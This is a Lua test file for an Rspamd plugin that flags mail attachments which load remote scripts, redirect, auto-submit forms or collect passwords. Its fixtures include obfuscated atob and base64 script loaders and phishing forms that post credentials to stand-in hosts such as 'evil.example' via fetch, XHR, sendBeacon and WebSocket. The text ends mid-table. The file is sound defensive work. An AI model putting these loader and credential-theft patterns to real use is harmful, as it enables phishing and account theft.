--[[
Tests of remote_script.lua with mocked Rspamd modules: no Rspamd needed.

Runs with any Lua 5.1-5.5 or LuaJIT:
  luajit custom-remote-script/test/remote_script_test.lua
or with the Lua of Wireshark (Windows):
  "C:\Program Files\Wireshark\tshark.exe" -X lua_script:custom-remote-script/test/remote_script_test.lua -G currentprefs

Prints "ALL TESTS PASSED" at the end; a failing check raises an error.
]]

local script = debug.getinfo(1, 'S').source:gsub('^@', ''):gsub('\\', '/')
local PLUGIN = (script:match('^(.*)/[^/]*$') or '.') .. '/../plugins.d/remote_script.lua'
local TESTS = PLUGIN:gsub('plugins%.d/[^/]*$', 'test/')
local ENV = (getfenv and getfenv(1)) or _ENV -- luacheck: ignore

local B64 = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/'

-- Padded with spaces first, so the result has no '='
local function b64encode(data)
  data = data .. string.rep(' ', -#data % 3)
  return (data:gsub('...', function(s)
    local a, b, c = s:byte(1, 3)
    local n, out = a * 65536 + b * 256 + c, ''
    for i = 3, 0, -1 do
      local idx = math.floor(n / 64 ^ i) % 64
      out = out .. B64:sub(idx + 1, idx + 1)
    end
    return out
  end))
end

local function b64decode(data)
  data = data:gsub('[^%w+/]', '')
  local missing = -#data % 4
  data = data .. ('A'):rep(missing)
  return (data:gsub('....', function(s)
    local n = 0
    for i = 1, 4 do n = n * 64 + B64:find(s:sub(i, i), 1, true) - 1 end
    return string.char(math.floor(n / 65536) % 256, math.floor(n / 256) % 256, n % 256)
  end):sub(1, -1 - missing))
end

-- rspamd_text
local function text(s)
  return {
    len = function() return #s end,
    str = function() return s end,
    span = function(_, i, n) return text(s:sub(i, i + n - 1)) end,
  }
end

local errors
-- LuaJIT has this module, the Lua that runs the tests may not
package.loaded.bit = rawget(_G, 'jit') and require 'bit' or load([[
  local function int(v) return math.tointeger(v) & 0xffffffff end
  local function signed(v) v = v & 0xffffffff return v >= 0x80000000 and v - 0x100000000 or v end
  return {
    bxor = function(...)
      local x = 0
      for _, v in ipairs({ ... }) do x = x ~ int(v) end
      return signed(x)
    end,
    band = function(a, b) return signed(int(a) & int(b)) end,
    bor = function(a, b) return signed(int(a) | int(b)) end,
    lshift = function(a, b) return signed(int(a) << (int(b) & 31)) end,
    rshift = function(a, b) return signed(int(a) >> (int(b) & 31)) end,
    arshift = function(a, b) return signed(signed(int(a)) >> (int(b) & 31) | (int(a) >> 31) * (0xffffffff << (32 - (int(b) & 31)))) end,
  }
]])()
package.loaded.rspamd_cryptobox_hash = dofile(TESTS .. (rawget(_G, 'jit') and 'hashes_luajit.lua' or 'hashes.lua'))
package.loaded.rspamd_util = {
  decode_base64 = function(s) return text(b64decode(s)) end,
  -- "Compressed" data is the header and the text backwards
  gzip_decompress = function(t) return text(t:str():sub(3):reverse()) end,
}
package.loaded.rspamd_logger = { errx = function(_, f) errors[#errors + 1] = f end }
package.loaded.lua_content = { get_specific = function(p) return p.specific end }
package.loaded.lua_maps = {
  map_add_from_ucl = function(list)
    if type(list) ~= 'table' then return nil end
    local set = {}
    for _, h in ipairs(list) do set[h] = true end
    return { get_key = function(_, k) return set[k] end }
  end,
}
package.loaded.rspamd_url = {
  create = function(pool, s, flags)
    assert(pool == 'pool' and flags[1] == 'content' and #flags == 1)
    assert(not s:find('broken', 1, true), 'invalid arguments')
    return not s:find('bad', 1, true) and { address = s } or nil
  end,
}
package.loaded.lua_util = {
  symbols_priorities = { top = 10, high = 9, medium = 5, low = 0 },
  disable_module = function() errors[#errors + 1] = 'disabled' end,
  override_defaults = function(def, new)
    local res = {}
    for k, v in pairs(def) do res[k] = v end
    for k, v in pairs(new) do
      res[k] = type(v) == 'table' and type(def[k]) == 'table' and package.loaded.lua_util.override_defaults(def[k], v) or v
    end
    return res
  end,
}

-- Loads the plugin; returns the callback (nil if there is none) and the names of
-- the registered symbols as keys
local function load_plugin(opts)
  local symbols = {}
  errors = {}
  ENV.rspamd_config = {
    get_all_opt = function() return opts end,
    register_symbol = function(_, s)
      symbols[#symbols + 1] = s
      assert(#symbols == 1 and s.type == 'prefilter' and s.name == 'REMOTE_SCRIPT_CHECK' or
        s.type == 'virtual' and s.parent == 1 and not symbols[s.name])
      symbols[s.name] = s
      return #symbols
    end,
  }
  local f = assert(io.open(PLUGIN, 'r'))
  local src = f:read('*a')
  f:close()
  local chunk
  if setfenv then
    chunk = assert(loadstring(src, '@remote_script.lua'))
    setfenv(chunk, ENV)
  else
    chunk = assert(load(src, '@remote_script.lua', 't', ENV))
  end
  chunk()
  return symbols[1] and symbols[1].callback, symbols
end

-- metas: { http-equiv, content } of each meta tag
local function html_text(srcs, mp, source, metas)
  return {
    is_html = function() return true end,
    get_content = function(_, kind)
      assert(kind == 'raw_utf')
      return text(source or '')
    end,
    get_mimepart = function() return mp end,
    get_html = function()
      return { foreach_tag = function(_, name, cb)
        if name == 'meta' then
          for _, meta in ipairs(metas or {}) do
            cb({ get_attribute = function(_, a) return meta[a == 'http-equiv' and 1 or a == 'content' and 2] end })
          end
          return
        end
        assert(name == 'script')
        cb({ get_attribute = function() return nil end }) -- an inline script
        for _, src in ipairs(srcs) do
          cb({ get_attribute = function(_, a) return a == 'src' and src or nil end })
        end
      end }
    end,
  }
end

-- spec: scripts (found by the parser in an HTML file), svg (SVG reader result),
-- page and page_metas (scripts and meta tags of a page in the SVG), source (of
-- either file)
local function make_part(id, spec)
  local p = { specific = spec.svg }
  function p:get_id() return id end
  function p:is_attachment() return spec.attachment ~= false end
  function p:get_filename() return spec.filename end
  function p:is_injected() return spec.parent ~= nil end
  function p:get_parent() return spec.parent end
  function p:get_content() return text(spec.source or '') end
  function p:get_text() return spec.scripts and html_text(spec.scripts, self, spec.source, spec.metas) or nil end
  return p
end

-- Options of the symbol joined with spaces, '-' if it was not inserted, and
-- those of the symbols for meta refresh and script redirects. Fourth result:
-- the addresses added to the links of the message, fifth: what is kept for
-- gpt_custom, sixth: options of the symbol for login pages
local function run(specs, opts)
  opts = opts or {}
  local callback, symbols = load_plugin(opts)
  local parts, texts = {}, {}
  for i, spec in ipairs(specs) do
    parts[i] = make_part(i, spec)
    if spec.page then
      texts[#texts + 1] = html_text(spec.page, make_part(0, { parent = parts[i] }), nil, spec.page_metas)
    end
  end
  local results, urls, kept = {}, {}, nil
  callback({
    cache_set = function(_, key, value)
      assert(key == 'remote_script_searched' and not kept)
      kept = value
    end,
    get_parts = function() return parts end,
    get_text_parts = function(_, virtual) return virtual and texts or {} end,
    get_mempool = function() return 'pool' end,
    inject_url = function(_, url) urls[#urls + 1] = url.address end,
    insert_result = function(_, name, weight, options)
      assert(symbols[name] and name ~= 'REMOTE_SCRIPT_CHECK')
      assert(weight == 1.0 and not results[name])
      results[name] = table.concat(options, ' ')
    end,
  })
  return results[opts.symbol or 'ATTACHMENT_REMOTE_SCRIPT'] or '-',
    results[opts.redirect_symbol or 'ATTACHMENT_META_REFRESH'] or '-',
    results[opts.script_redirect_symbol or 'ATTACHMENT_SCRIPT_REDIRECT'] or '-',
    #urls > 0 and table.concat(urls, ' ') or '-', kept,
    results[opts.login_symbol or 'ATTACHMENT_LOGIN_FORM'] or '-'
end

local failures = 0
local function expect(what, got, wanted)
  if got ~= wanted then
    failures = failures + 1
    print(string.format('FAIL: %s: got "%s", expected "%s"', what, tostring(got), tostring(wanted)))
  else
    print('ok: ' .. what)
  end
end

-- HTML files
expect('remote script', run({ { scripts = { 'https://artemis.example/t.js?id=1&fb=2' } } }), 'artemis.example')
expect('each host once', run({ { scripts = { 'https://a.example/1.js', 'HTTPS://A.example:443/2.js' } },
  { scripts = { '//b.example/x', 'http://a.example' } } }), 'a.example b.example')
expect('odd but valid addresses', run({ { scripts = { ' \n https:\\\\a.example\\x', 'https:/b.example/', 'ht\ttps:c.example',
  '///d.example/x', 'https://code.jquery.com:x@e.example./y' } } }), 'a.example b.example c.example d.example e.example')
expect('not remote', run({ { scripts = { 'app.js', '/app.js', 'data:text/javascript,//x.example/', 'ftp://x.example/a',
  'https://', '' } } }), '-')
expect('mail body is not an attachment', run({ { attachment = false, scripts = { 'https://a.example/' } } }), '-')
expect('inline part with a file name', run({ { attachment = false, filename = 'invoice.html',
  scripts = { 'https://a.example/' } } }), 'a.example')
expect('no attachment', run({}), '-')

-- SVG files
local function svg(external, ...)
  local resources = { { kind = 'image', url = 'https://img.example/a.png' } }
  for _, u in ipairs({ ... }) do resources[#resources + 1] = { kind = 'script', url = u } end
  return { tag = 'svg', external_scripts = external, resources = resources }
end
expect('SVG script', run({ { svg = svg(1, 'https://svg.example/a.js') } }), 'svg.example')
expect('SVG without scripts', run({ { svg = svg(0) } }), '-')
expect('page in an SVG', run({ { svg = svg(0), page = { 'https://page.example/a.js' } } }), 'page.example')
expect('page in another document', run({ { svg = { tag = 'pdf' }, page = { 'https://page.example/a.js' } } }), '-')
expect('SVG in an SVG', run({ { svg = svg(2, 'https://svg.example/a.js') } }), 'svg.example embedded')
expect('unreadable SVG', run({ { svg = { tag = 'svg', suspicious = true } } }), '-')

-- Scripts in base64 data and scripts added by another script
local tag = b64encode('<html><body><script src="https://hidden.example/x.js"></script></body></html>')
local created = b64encode("var s=document.createElementNS('http://www.w3.org/2000/svg','script');" ..
  "s.src='https:\\/\\/hidden.example\\/x.js';document.documentElement.appendChild(s);")
for what, body in pairs({
  ['data: address'] = '<script href="data:text/javascript;base64,' .. created .. '"/>',
  ['atob in CDATA'] = '<script><![CDATA[document.write(atob("' .. tag .. '"))]]></script>',
  ['escaped quotes'] = '<script>eval(atob(&quot;' .. created .. '&quot;))</script>',
  ['event handler'] = '<g onload="eval(atob(&#39;' .. created .. '&#39;))"/>',
  ['nested SVG'] = '<image href="data:image/svg+xml;base64,' ..
      b64encode('<svg><script xlink:href="https://hidden.example/x.js"/></svg>') .. '"/>',
}) do
  expect('SVG, base64: ' .. what, run({ { svg = { tag = 'svg' }, source = '<svg>' .. body .. '</svg>' } }), 'hidden.example')
  expect('HTML, base64: ' .. what, run({ { scripts = {}, source = '<html>' .. body .. '</html>' } }), 'hidden.example')
end

-- Code encoded more than once
local function atob_code(code) return b64encode("eval(atob('" .. b64encode(code) .. "'))") end
local loader = 'document.write("<script src=https://hidden.example/x.js></" + "script>");'
for what, body in pairs({
  ['atob twice'] = '<script>eval(atob(atob("' .. b64encode(tag) .. '")))</script>',
  ['atob three times'] = '<script>eval(atob(atob(atob("' .. b64encode(b64encode(tag)) .. '"))))</script>',
  ['wrapped lines'] = '<script>eval(atob(atob("' .. b64encode((tag:gsub(('.'):rep(20), '%0\r\n'))) .. '")))</script>',
  ['code in code'] = '<script>eval(atob("' .. atob_code(loader) .. '"))</script>',
  ['code in code in code'] = '<script>eval(atob("' ..
      b64encode("eval(atob('" .. atob_code(loader) .. "'))") .. '"))</script>',
  ['escaped quotes in code'] = '<script>eval(atob("' ..
      b64encode('document.write("<b onclick=eval(atob(\\"' .. created .. '\\"))>")') .. '"))</script>',
  ['data: address in code'] = '<script>eval(atob("' ..
      b64encode('location="data:text/html;base64,' .. tag .. '"') .. '"))</script>',
  ['code in a data: address'] = '<script href="data:text/javascript;base64,' .. atob_code(loader) .. '"/>',
  ['template string'] = '<script>eval(atob(`' .. atob_code(loader) .. '`))</script>',
}) do
  expect('SVG, encoded again: ' .. what, run({ { svg = { tag = 'svg' }, source = '<svg>' .. body .. '</svg>' } }), 'hidden.example')
  expect('HTML, encoded again: ' .. what, run({ { scripts = {}, source = '<html>' .. body .. '</html>' } }), 'hidden.example')
end
local decoys = '<i a="' .. ('A'):rep(40) .. '" b="' .. ('B'):rep(40) .. '">'
-- In an unknown function: atob() is worked out without this limit
local long_code = b64encode('eval(decode("' .. b64encode(loader) .. '"))')
expect('nested data counts for the limit', run({ { scripts = {},
  source = decoys .. '<script>eval(decode("' .. long_code .. '"))</script>' } }, { max_base64_blobs = 3 }), '-')
expect('one more is enough', run({ { scripts = {},
  source = decoys .. '<script>eval(decode("' .. long_code .. '"))</script>' } }, { max_base64_blobs = 4 }), 'hidden.example')
local image = 'i.src="data:image/png;base64,' .. b64encode('<script src="https://png.example/"></script>') .. '"'
expect('image data in code', run({ { scripts = {},
  source = '<script>eval(atob("' .. b64encode(image) .. '"))</script>' } }), '-')

-- Addresses put together from pieces
local create = 'var s=document.createElement("script");'
for what, case in pairs({
  ['pieces'] = { create .. 's.src="https://"+"evil"+ \'.example\' + "/x.js";' },
  ['tag in pieces'] = { 'document.write("<scr"+"ipt src=\'https://"+"evil.example/x.js\'></scr"+"ipt>");' },
  ['variables'] = { create .. 'var a="https://", b = "evil"; const c=b+".example"; s.src=a+c+"/x.js";' },
  ['+='] = { create .. 'let u="ht"; u+="tps:"; u += "//evil."; u+="example/x"; s.src=u;' },
  ['src +='] = { create .. 's.src="https://"; s.src+="evil.example/x";' },
  ['tag built with +='] = { 'var t="<script src=//evil"; t+=".example/x"; t+="></scr"; t+="ipt>"; $("p").html(t);' },
  ['concat'] = { create .. 's.src="https://".concat("evil",".example")+"/x.js";' },
  ['concat of a variable'] = { create .. 'var p="https://"; s.src=p.concat("evil.example");' },
  ['join'] = { create .. 's.src=["https:","","evil.example","x.js"].join("/");' },
  ['template'] = { create .. 'var h="evil"; s.src=`https://${h}.example/x`;' },
  ['protocol of the page'] = { create .. 's.src=location.protocol+"//evil.example/x.js";' },
  ['setAttribute'] = { create .. 's.setAttribute("src", "https://"+"evil.example/x");' },
  ['name of the element'] = { 's=document.createElement("scr"+"ipt");s.src="//evil.example/x";' },
  ['escaped slashes'] = { create .. 's.src="https:\\/\\/"+"evil.example\\/x";' },
  ['unknown path'] = { create .. 's.src="https://evil"+".example/?e="+mail;' },
  ['unknown part of the host'] = { create .. 's.src="https://"+rnd(5)+".evil"+".example/x";', '{rnd}.evil.example' },
  ['inside a string'] = { 'setTimeout("var s=document.createElement(\\"script\\");s.src=\\"//evil\\"+\\".example/x\\"")' },
  ['base64 in pieces'] = { 'eval(atob("' .. tag:sub(1, 30) .. '"+"' .. tag:sub(31) .. '"))', 'hidden.example' },
  ['data: address in pieces'] = { 'location="data:text/html;base64,"+"' .. tag .. '"', 'hidden.example' },
  ['pieces in base64'] = { 'eval(atob("' .. b64encode(create .. 's.src="https://"+"evil.example/x"') .. '"))' },
  -- No script from another host
  ['own host'] = { create .. 's.src="https://"+location.host+"/x.js";', '-' },
  ['call before +'] = { create .. 's.src=f("https://")+"evil.example";', '-' },
  ['comparison'] = { create .. 'if (s.src=="https://"+"evil.example/") {}', '-' },
  ['forgotten value'] = { create .. 'var a="https://"; a=g(); s.src=a+"evil.example";', '-' },
  ['picture'] = { 'i=new Image();i.src="https://"+"img.example/a.png";', '-' },
}) do
  local wanted = case[2] or 'evil.example'
  expect('HTML, pieces: ' .. what, run({ { scripts = {}, source = '<html><script>' .. case[1] .. '</script>' } }), wanted)
  expect('SVG, pieces: ' .. what, run({ { svg = { tag = 'svg' }, source = '<svg><g onload="' ..
    case[1]:gsub('"', '&quot;') .. '"/></svg>' } }), wanted)
end
expect('SVGZ is unpacked', run({ { svg = { tag = 'svg' },
  source = '\31\139' .. ('<svg><script>eval(atob("' .. created .. '"))</script></svg>'):reverse() } }), 'hidden.example')
expect('SVG in an SVG is found in the data', run({ { svg = svg(2, 'https://svg.example/a.js'),
  source = '<svg><script href="//svg.example/a.js"/><image href="data:image/svg+xml;base64,' ..
      b64encode('<svg><script href="https://inner.example/b.js"/></svg>') .. '"/></svg>' } }), 'svg.example inner.example')
expect('base64 redirect without a script', run({ { svg = { tag = 'svg' },
  source = '<script>eval(atob("' .. b64encode('window.location.href="https://login.example/"; // go on') .. '"))</script>' } }), '-')
expect('image data and commented out tags', run({ { scripts = {}, source = '<img src="data:image/png;base64,' ..
  b64encode('<script src="https://png.example/"></script>') .. '"><!-- <script src="https://old.example/"></script> -->' } }), '-')
expect('limit of the scan', run({ { scripts = {}, source = string.rep(' ', 200) .. '<script src="https://a.example/"></script>' } },
  { max_scan_bytes = 100 }), '-')

-- What gpt_custom takes over
local page = '<script>eval(atob("' .. created .. '"))</script>'
local function kept_search(specs, opts) return (select(5, run(specs, opts))) end
local kept = kept_search({ { scripts = { '//a.example/', 'local.js' }, source = page .. '<script src="//b.example/?a&amp;b">' },
  { svg = svg(3, 'https://svg.example/a.js'), source = page, page = { 'https://page.example/a.js' } } })
expect('kept: HTML', table.concat(kept.html1.scripts, ' ') .. #kept.html1.blobs .. tostring(kept.html1.unlisted),
  '//a.example/ local.js //b.example/?a&b https://hidden.example/x.js1false')
expect('kept: SVG', table.concat(kept.svg2.scripts, ' ') .. #kept.svg2.blobs .. tostring(kept.svg2.unlisted),
  'https://svg.example/a.js https://hidden.example/x.js https://page.example/a.js1true')
kept = kept_search({ { scripts = {}, source = page }, { scripts = { '//a.example/' }, source = page } }, { max_scan_bytes = #page })
expect('kept: limits reached', #kept.html1.blobs .. #kept.html2.blobs .. kept.html2.scripts[1], '10//a.example/')
expect('kept: nothing searched', kept_search({}), nil)
kept = kept_search({ { scripts = {}, source = '<script>location="//a.example/";a.href="//b.example/";a.click();f.submit()</script>' ..
  '<form action="//c.example/"></form>' } })
expect('kept: redirects', kept.html1.redirects[1] .. kept.html1.opened[1] .. kept.html1.sent[1],
  '//a.example///b.example///c.example/')

-- Meta refresh: a symbol of its own, unless HTML_META_REFRESH_URL finds it
local function redirect(specs, opts)
  local _, hosts = run(specs, opts)
  return hosts
end
local usual = '<html><meta http-equiv="refresh" content="0; url=https://evil.example/x">'
local refresh = '<meta content="0; url=https://evil.example/x" http-equiv="refresh">'
expect('usual meta refresh is left to Rspamd', redirect({ { scripts = {}, source = usual,
  metas = { { 'refresh', '0; url=https://evil.example/x' } } } }), '-')
expect('usual and hidden meta refresh', redirect({ { scripts = {}, source = usual ..
  '<script>document.write(atob("' .. b64encode('<meta http-equiv="refresh" content="0; url=//other.example/">') .. '"))</script>' } }),
  'other.example')
expect('meta refresh found by the parser', redirect({ { scripts = {},
  metas = { { 'Refresh', '0; URL=https://evil.example/x' }, { nil, 'text/html' }, { 'refresh', nil } } } }), 'evil.example')
expect('meta refresh in a page in an SVG', redirect({ { svg = { tag = 'svg' }, page = {},
  page_metas = { { 'refresh', '0;url=https://evil.example/' } } } }), 'evil.example')
for what, tag_source in pairs({
  ['other order'] = refresh,
  ['single quotes'] = "<META HTTP-EQUIV='Refresh' CONTENT='1;URL=https://evil.example/'/>",
  ['no quotes'] = '<meta http-equiv=refresh content=0;url=https://evil.example/>',
  ['quoted address'] = '<meta content="0; url=\'https://evil.example/\'" http-equiv="refresh">',
  ['quotes as entities'] = '<meta content="0; url=&quot;https://evil.example/&quot;" http-equiv="refresh">',
  ['no url='] = '<meta http-equiv="refresh" content="0;https://evil.example/">',
  ['comma'] = '<meta http-equiv="refresh" content="0.5 , url = https://evil.example/">',
  ['written by a script'] =
    '<script>document.write("<meta http-equiv=\\"refresh\\" content=\\"0; url=https:\\/\\/evil.example\\/\\">")</script>',
  ['in pieces'] = '<script>document.write("<me"+"ta http-equiv=\'refresh\' content=\'0; url=https://evil"+".example/\'>")</script>',
  ['base64'] = '<script>document.write(atob("' .. b64encode(usual:gsub('^<html>', '')) .. '"))</script>',
  ['base64 twice'] = '<script>document.write(atob(atob("' .. b64encode(b64encode(refresh)) .. '")))</script>',
  ['data: address'] = '<iframe src="data:text/html;base64,' .. b64encode(refresh) .. '"></iframe>',
}) do
  expect('HTML, meta refresh: ' .. what, redirect({ { scripts = {}, source = tag_source } }), 'evil.example')
  expect('SVG, meta refresh: ' .. what, redirect({ { svg = { tag = 'svg' }, source = '<svg>' .. tag_source .. '</svg>' } }),
    'evil.example')
end
expect('usual meta refresh in an SVG', redirect({ { svg = { tag = 'svg' }, source = '<svg><foreignObject>' ..
  '<h:meta http-equiv="refresh" content="0; url=https://evil.example/"/></foreignObject></svg>' } }), 'evil.example')
expect('no redirect to another host', redirect({ { scripts = {}, source = '<meta content="0; url=page2.html" http-equiv="refresh">' ..
  '<meta content="300" http-equiv="refresh"><meta content="0;url=https://a.example/" name="refresh">' ..
  '<meta http-equiv="default-style" content="0;url=https://d.example/">' ..
  '<meta property="og:url" content="https://b.example/"><!-- ' .. refresh .. ' -->' ..
  '<metadata content="0;url=https://c.example/" http-equiv="refresh">' } }), '-')
expect('a redirect is no script', run({ { scripts = {}, source = refresh } }), '-')
expect('a script is no redirect', redirect({ { scripts = { 'https://a.example/' },
  source = '<script src="//b.example/"></script>' } }), '-')
expect('redirect to an ignored host', redirect({ { scripts = {}, source = refresh } }, { ignore_hosts = { 'evil.example' } }), '-')
expect('name of the redirect symbol', redirect({ { scripts = {}, source = refresh } }, { redirect_symbol = 'MY_REDIRECT' }), 'evil.example')

-- Scripts that open a page of another host
local function script_redirect(specs, opts)
  local _, _, hosts = run(specs, opts)
  return hosts
end
for what, case in pairs({
  ['location'] = { 'location="https://evil.example/"' },
  ['location.href'] = { "window.location.href = 'https://evil.example/?e=' + mail;" },
  ['document.location'] = { 'top.document.location=`//evil.example/`' },
  ['replace'] = { 'window.location.replace("https://evil.example/")' },
  ['assign'] = { 'self.location.assign ( "https://evil.example/" )' },
  ['window.open'] = { 'window.open("https://evil.example/", "_self")' },
  ['names as strings'] = { 'window["location"][\'href\'] = "https://evil.example/"' },
  ['replace as a string'] = { 'window["location"]["replace"]("https://evil.example/")' },
  ['brackets in the middle'] = { 'window["location"].assign("https://evil.example/")' },
  ['variable'] = { 'var u="https://evil"; u+=".example/"; function go(){location.href=u}' },
  ['pieces'] = { 'location.replace("https://"+"evil"+".example/")' },
  ['code in a string'] = { 'setTimeout("location.href=\\"https://evil.example/\\"", 0)' },
  ['code in pieces'] = { 'eval("loca"+"tion.href=\'https://"+"evil.example/\'")' },
  ['base64'] = { 'eval(atob("' .. b64encode('window.location.href="https://evil.example/";') .. '"))' },
  ['page in pieces'] = { 'document.write("<body onload=location.href=\'https://"+"evil.example/\'>")' },
  -- No other host, or no redirect
  ['local page'] = { 'location.href="page2.html";location="#top";location.replace("/x")', '-' },
  ['own host'] = { 'location.href="https://"+location.host+"/x"', '-' },
  ['https version of the page'] = { 'location.href=location.href.replace("http://","https://")', '-' },
  ['comparison'] = { 'if(location.href=="https://a.example/"||location.href!="https://b.example/"){}', '-' },
  ['other names'] = { 'allocation="https://a.example/";x.locations="https://b.example/";s.replace("https://c.example/","")', '-' },
  ['new window'] = { 'window.open("https://a.example/");window.open("https://b.example/","_blank")', '-' },
  ['request'] = { 'xhr.open("GET","https://a.example/","_self")', '-' },
}) do
  local wanted = case[2] or 'evil.example'
  expect('HTML, script redirect: ' .. what, script_redirect({ { scripts = {}, source = '<html><script>' .. case[1] ..
    '</script>' } }), wanted)
  expect('SVG, script redirect: ' .. what, script_redirect({ { svg = { tag = 'svg' }, source = '<svg onload="' ..
    case[1]:gsub('"', '&quot;') .. '"/>' } }), wanted)
end
expect('attribute is no redirect', script_redirect({ { scripts = {},
  source = '<p data-location="https://a.example/">location: https://b.example/</p>' } }), '-')
expect('script redirect is no script', run({ { scripts = {}, source = '<script>location="https://a.example/"</script>' } }), '-')
expect('script redirect is no meta refresh', redirect({ { scripts = {}, source = '<script>location="//a.example/"</script>' } }), '-')
expect('script redirect to an ignored host', script_redirect({ { scripts = {}, source = '<script>location="//a.example/"</script>' } },
  { ignore_hosts = { 'a.example' } }), '-')

-- Links that a script clicks and forms that it submits
local link = '<a id="go" class="btn big" href="https://evil.example/">x</a>'
local form = '<form id="f" action="https://evil.example/post" method="post"><input type="submit" id="send"></form>'
local make_link = 'var a=document.createElement("a");a.href="https://evil.example/";'
for what, case in pairs({
  ['new link'] = { '', make_link .. 'a.click();' },
  ['new link in pieces'] = { '', 'var q=document.createElement("a");q.href="https://"+"evil.example/";document.body.append(q);q.click()' },
  ['link of an object'] = { '', 'this.link.href="https://evil.example/";this.link.click();' },
  ['setAttribute'] = { '', 'l.setAttribute("href","https://evil.example/");l.click()' },
  ['mouse event'] = { '', make_link .. 'a.dispatchEvent(new MouseEvent("click", {bubbles:true}))' },
  ['click as a string'] = { '', make_link .. 'a["click"]()' },
  ['by id'] = { link, 'document.getElementById("go").click()' },
  ['by id, variable'] = { link, 'const l = document.getElementById("go"); setTimeout(() => l.click(), 100)' },
  ['by id, address set'] = { '<a id="go">',
    'document.getElementById("go").href="https://evil.example/";document.getElementById("go").click()' },
  ['by id alone'] = { link, 'go.click()' },
  ['by class'] = { link, 'document.querySelector("a.btn").click()' },
  ['by class, index'] = { link, 'document.getElementsByClassName("big")[0].click()' },
  ['by tag'] = { link .. '<a href="https://second.example/">', 'document.querySelector("a[href]").click()' },
  ['first link'] = { link .. '<a href="https://second.example/">', 'document.links[0].click()' },
  ['jQuery'] = { link, '$("#go")[0].click();' },
  ['jQuery trigger'] = { link, '$("#go").trigger("click")' },
  ['click in base64'] = { link, 'eval(atob("' .. b64encode('document.getElementById("go").click(); // open it now') .. '"))' },
  ['form'] = { form, 'document.forms[0].submit()' },
  ['form by name'] = { form, 'document.forms["f"].submit()' },
  ['requestSubmit'] = { form, 'f.requestSubmit(send)' },
  ['prototype'] = { form, 'HTMLFormElement.prototype.submit.call(f)' },
  ['button of a form'] = { form, 'document.getElementById("send").click()' },
  ['form of a script'] = { '', 'var f=document.createElement("form");f.method="POST";f.action="https://"+"evil.example/";f.submit()' },
  ['form written by a script'] = { '', 'document.write("<form action=\'https://"+"evil.example/\'></form>");document.forms[0].submit()' },
  -- Nothing opens by itself, or on no other host
  ['link not clicked'] = { link, 'document.getElementById("other").click()', '-' },
  ['waits for a click'] = { link, '$("#go").click(function(){track("click")});go.addEventListener("click",f)', '-' },
  ['waits for submit'] = { form, '$("#f").submit(function(e){check(e)});f.addEventListener("submit",g)', '-' },
  ['form not submitted'] = { form, 'document.getElementById("f").reset()', '-' },
  ['another new link clicked'] = { '', make_link .. 'var b=document.createElement("a");b.href="#x";b.click()', '-' },
  ['download'] = { '', 'var a=document.createElement("a");a.href=URL.createObjectURL(b);a.download="x";a.click()', '-' },
  ['local link and form'] = { '<a id="go" href="#top"><form action="/x">', 'go.click();document.forms[0].submit()', '-' },
  ['new link clicked, others not'] = { '<a href="https://evil.example/">',
    'var a=document.createElement("a");a.href="#x";a.click()', '-' },
}) do
  local wanted = case[3] or 'evil.example'
  expect('HTML, by script: ' .. what, script_redirect({ { scripts = {}, source = '<html>' .. case[1] .. '<script>' .. case[2] ..
    '</script>' } }), wanted)
  expect('SVG, by script: ' .. what, script_redirect({ { svg = { tag = 'svg' }, source = '<svg onload="' ..
    case[2]:gsub('"', '&quot;') .. '">' .. case[1]:gsub('<(%a)', '<h:%1') .. '</svg>' } }), wanted)
end

-- Pages that ask for a password and send it to another host
local function login(specs, opts)
  local _, _, _, _, _, hosts = run(specs, opts)
  return hosts
end
local field = '<input type="email" name="user"><input type="password" name="p">'
local function login_form(attrs, inputs) return '<form method="post" ' .. attrs .. '>' .. (inputs or field) .. '</form>' end
local evil_form = 'action="https://evil.example/post.php"'
for what, case in pairs({
  ['form'] = { login_form(evil_form), '' },
  ['form without quotes'] = { '<FORM METHOD=POST ACTION=https://evil.example/a><INPUT NAME=x TYPE=PASSWORD></FORM>', '' },
  ['form with entities'] = { login_form('action="&#104;ttps://evil.example/"'), '' },
  ['named as a password'] = { login_form(evil_form, '<input type="text" placeholder="Your Password">'), '' },
  ['field that looks like one'] = { login_form(evil_form, '<input class="k" type="text">') .. '<style>.k{-webkit-text-security:disc}</style>', '' },
  ['address on the button'] = { login_form('', field .. '<button formaction="https://evil.example/">OK</button>'), '' },
  ['base address'] = { '<base href="https://evil.example/x/">' .. login_form('action="post.php"'), '' },
  ['base address, path'] = { '<base href="//x"><base href="https://evil.example">' .. login_form('action="/post.php"'), '' },
  ['form set by a script'] = { login_form('id="f"'), 'document.getElementById("f").action="https://"+"evil.example/p"' },
  ['form set by jQuery'] = { login_form('id="f"'), '$("#f").attr("action","https://evil.example/p")' },
  ['form written by a script'] = { '', 'document.write("<form action=\'https://"+"evil.example/\'><input type=\'password\'></form>")' },
  ['page in base64'] = { '', 'document.write(atob("' .. b64encode('<html><body>' .. login_form(evil_form) .. '</body></html>') .. '"))' },
  ['field made by a script'] = { '', 'i=document.createElement("input");i.type="password";fetch("https://evil.example/",{method:"POST",body:i.value})' },
  ['fetch'] = { field, 'b.onclick=async()=>{await fetch("https://evil.example/p",{method:"POST",body:new FormData(f)})}' },
  ['fetch, variable'] = { field, 'const u="https://evil.example";b.onclick=function(){window.fetch(u+"/p?x="+p.value).then(r=>r.json())}' },
  ['fetch, atob'] = { field, 'fetch(atob("' .. b64encode('https://evil.example/p') .. '"),{method:"POST"})' },
  ['fetch in base64'] = { field, 'eval(atob("' .. b64encode('b.onclick=()=>fetch("https://evil.example/p",{method:"POST"})') .. '"))' },
  ['fetch in pieces'] = { field, 'eval("fetch(\'https://"+"evil.example/\')")' },
  ['XMLHttpRequest'] = { field, 'var x=new XMLHttpRequest();x.open("POST","https://evil.example/p",true);x.send(d)' },
  ['jQuery ajax'] = { field, '$.ajax({ type: "POST", url: "https://evil.example/p", data: d })' },
  ['jQuery ajax, address first'] = { field, '$.ajax({"url":"https://evil.example/p",type:"POST"})' },
  ['jQuery ajax, variable'] = { field, 'var h="https://evil.example/";jQuery.ajax({dataType:"JSON",\n  url: h + "p"})' },
  ['jQuery post'] = { field, '$.post("https://evil.example/p",{p:v},function(r){})' },
  ['axios'] = { field, 'axios.post("https://evil.example/p",d)' },
  ['axios, options'] = { field, 'axios({method:"post",url:"https://evil.example/p"})' },
  ['sendBeacon'] = { field, 'navigator.sendBeacon("https://evil.example/p",d)' },
  ['WebSocket'] = { field, 'const s=new WebSocket("wss://evil.example/p")' },
  ['Telegram without a password'] = { '<input name="code">',
